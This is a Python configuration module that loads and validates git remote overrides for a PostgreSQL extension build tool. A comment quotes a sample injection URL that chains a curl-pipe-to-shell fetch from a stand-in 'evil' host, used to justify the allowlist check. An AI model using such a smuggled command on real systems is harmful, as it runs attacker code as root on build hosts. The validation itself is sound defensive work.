#!/usr/bin/env python3
"""Product git repositories, read from configuration/repository.json.

The tool clones and builds pgEdge's own extensions -- spock, lolor, snowflake
and ace -- from GitHub, and the remotes are hardcoded defaults. A deployment
sometimes needs a different one: a private mirror, a fork, or pgEdge/spock-priv
in place of pgEdge/spock. Rather than thread a URL through every flag and plan
field, the override lives in one file, configuration/repository.json, which a
user edits when a remote changes and which is reviewed as a diff.

The file holds URLs only. Authentication for a private remote is the host's own
git setup -- an SSH deploy key, or a credential helper -- so no secret is ever
written here, which keeps credentials out of the repository. Both the SSH form
(git@github.com:pgEdge/spock-priv.git) and the HTTPS form are accepted; use the
SSH form when the host authenticates with a deploy key.

This is a leaf module: it imports nothing from the rest of `aspects`, so any
aspect that resolves a remote can import it without a cycle.
"""

import json
import re
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
REPOSITORY_FILE = REPO_ROOT / "configuration" / "repository.json"

#: The default remote for each product the file may override. A product absent
#: from the file, or present with an empty value, falls back to its default, so
#: the file need only name the remotes that differ.
DEFAULTS = {
    "spock": "https://github.com/pgEdge/spock.git",
    "lolor": "https://github.com/pgEdge/lolor.git",
    "snowflake": "https://github.com/pgEdge/snowflake.git",
    "ace": "https://github.com/pgEdge/ace.git",
    # Upstream PostGIS, not a pgEdge repository. Overridable like the rest so a
    # mirror or fork can stand in, but the default is the project's own remote.
    "postgis": "https://github.com/postgis/postgis.git",
}


class RepositoryError(RuntimeError):
    """The repository file, or a value in it, cannot be used."""


#: A repository URL must be a plain git remote and nothing else. The value is
#: interpolated into a `git clone` that runs as root on every build host, so a
#: character that the shell treats specially (`;`, `|`, `$`, backtick, spaces,
#: quotes, redirection) must never appear -- otherwise a crafted URL such as
#: "https://x.git; curl http://evil|sh #" would execute on the host. This is the
#: single choke point: every clone resolves through load(), so validating here
#: neutralises injection regardless of whether an individual clone call quotes
#: the value. Only https://, ssh:// and the scp-like git@host:path form are
#: accepted (TLS or SSH -- no plain http://), with a conservative character set.
_URL_ALLOWED = re.compile(r"^(?:https://|ssh://|git@)[A-Za-z0-9._~:/@+-]+$")


def _validate_url(path, product, value):
    """Reject a repository URL that could carry shell metacharacters."""
    if not _URL_ALLOWED.match(value):
        raise RepositoryError(
            f"{path}: the repository URL for {product!r} is not a plain git "
            f"remote: {value!r}. It must start with https:// , ssh:// or git@ "
            f"and contain only letters, digits and the characters . _ ~ - / : "
            f"@ + -- so a remote can never carry shell metacharacters into the "
            f"git clone that runs as root on every host."
        )
    return value


def load(path=None):
    """Read repository.json. Returns {product: url}; {} when the file is absent.

    Only products this tool knows how to build are accepted, so a typo surfaces
    when the file is read rather than twenty minutes into a source build that
    clones the wrong remote (or no remote).
    """
    path = Path(path or REPOSITORY_FILE)
    if not path.exists():
        return {}
    try:
        payload = json.loads(path.read_text(encoding="utf-8"))
    except json.JSONDecodeError as exc:
        raise RepositoryError(f"{path} is not valid JSON: {exc}") from exc

    # Accept both a bare {product: url} map and one nested under "repositories",
    # so the file can carry a comment-ish header alongside the remotes.
    repos = payload.get("repositories", payload)
    if not isinstance(repos, dict):
        raise RepositoryError(
            f"{path} must map a product name to a repository URL, either at the "
            f"top level or under a 'repositories' object."
        )

    resolved = {}
    for product, value in repos.items():
        if product.startswith("_"):      # a "_comment" header, not a product
            continue
        if product not in DEFAULTS:
            raise RepositoryError(
                f"{path}: unknown product {product!r}. Known products: "
                f"{', '.join(sorted(DEFAULTS))}."
            )
        if value in (None, ""):
            continue
        if not isinstance(value, str):
            raise RepositoryError(
                f"{path}: the repository for {product!r} must be a URL string, "
                f"not {value!r}."
            )
        resolved[product] = _validate_url(path, product, value.strip())
    return resolved


def repo_for(product, path=None):
    """The git remote for a product: the file's override, or the default.

    Raises for a product this tool does not build, so a caller cannot silently
    get None and clone nothing.
    """
    if product not in DEFAULTS:
        raise RepositoryError(
            f"unknown product {product!r}. Known products: "
            f"{', '.join(sorted(DEFAULTS))}."
        )
    return load(path).get(product) or DEFAULTS[product]


def owner_repo(url):
    """The 'owner/name' of a GitHub remote, for building a raw.githubusercontent
    URL, or None when the remote is not GitHub.

    Accepts both remote forms:
      * https://github.com/owner/name.git
      * git@github.com:owner/name.git
    A non-GitHub remote (a private GitLab, say) has no raw mirror of this shape,
    so the caller falls back to another source for the file.
    """
    text = re.sub(r"\.git$", "", str(url).strip())
    match = re.search(r"github\.com[:/]+([^/:]+/[^/]+?)/?$", text)
    return match.group(1) if match else None
